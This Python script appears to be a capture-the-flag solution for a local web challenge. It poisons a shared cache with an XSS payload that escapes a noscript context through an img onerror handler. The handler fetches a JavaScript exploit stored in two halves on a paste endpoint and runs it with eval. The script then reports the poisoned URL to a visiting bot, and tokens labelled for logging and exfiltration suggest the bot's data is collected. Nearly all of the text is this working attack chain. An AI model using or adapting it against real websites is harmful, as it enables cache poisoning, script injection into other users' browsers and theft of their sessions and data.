import http.client, json, os, re, sys, time, urllib.parse

HOST = os.environ.get("GIFT_HOST", "127.0.0.1")
PORT = int(os.environ.get("GIFT_PORT", "6012"))
HERE = os.path.dirname(os.path.abspath(__file__))
PAYLOAD = os.path.join(HERE, "exploit.js")


def req(path, headers=None, method="GET", body=None, timeout=20):
    c = http.client.HTTPConnection(HOST, PORT, timeout=timeout)
    try:
        c.request(method, path, body=body, headers=headers or {})
        r = c.getresponse()
        d = r.read()
        h = {k.lower(): v for k, v in r.getheaders()}
        return r.status, h, d
    finally:
        c.close()


def mint():
    s, h, d = req("/studio", {"Host": "cache:8080"})
    t = d.decode("utf-8", "replace")
    m = re.search(r'id="team"[^>]*value="([A-Za-z0-9_-]{32})"', t) or re.search(r'value="([A-Za-z0-9_-]{32})"', t)
    assert s == 200 and m, (s, len(d))
    return m.group(1)


def main():
    team, s1, s2, t_log, t_exf = (mint() for _ in range(5))
    src = open(PAYLOAD, encoding="utf-8").read()
    src = src.replace("var LOG='LOGT', EXF='EXFT';", "var LOG='%s', EXF='%s';" % (t_log, t_exf))
    b = src.encode("utf-8")
    mid = (len(b) + 1) // 2
    p1, p2 = b[:mid], b[mid:]
    assert len(p1) <= 4096 and len(p2) <= 4096, (len(p1), len(p2))

    for tok, body in ((s1, p1), (s2, p2)):
        s, _, _ = req("/drop?t=" + tok, {"Content-Type": "text/plain; charset=utf-8"}, "POST", body)
        s2v, _, d2 = req("/drop?t=" + tok)
        assert s == 200 and s2v == 200 and d2 == body, (s, s2v)

    for tok in (t_log, t_exf):
        req("/drop?t=" + tok, {"Content-Type": "text/plain"}, "POST", b"")

    loader = "Promise.all([fetch(`/drop?t=%s`).then(r=>r.text()),fetch(`/drop?t=%s`).then(r=>r.text())]).then(a=>eval(a[0]+a[1]))" % (s1, s2)
    raw = "<div title='</noscript><img src=x onerror=\"" + loader + "\">'></div>"
    enc = urllib.parse.quote(raw, safe="")
    url = "http://cache:8080/studio?team=" + team

    s, h, d = req("/studio?team=%s&html=%s" % (team, enc), {"Host": "cache:8080"})
    print("poison", s, h.get("x-cache-status"), len(d))
    s, h, d = req("/studio?team=%s" % team, {"Host": "cache:8080"})
    txt = d.decode("utf-8", "replace")
    print("verify", s, h.get("x-cache-status"), "loader?", loader in txt)
    assert loader in txt

    s, h, d = req("/api/report", {"Content-Type": "application/json"}, "POST", json.dumps({"url": url}))
    print("report", s, d.decode("utf-8", "replace")[:400])

    print("team", team)
    print("url", url)
    print("s1", s1)
    print("s2", s2)
    print("log", t_log)
    print("exf", t_exf)


if __name__ == "__main__":
    main()
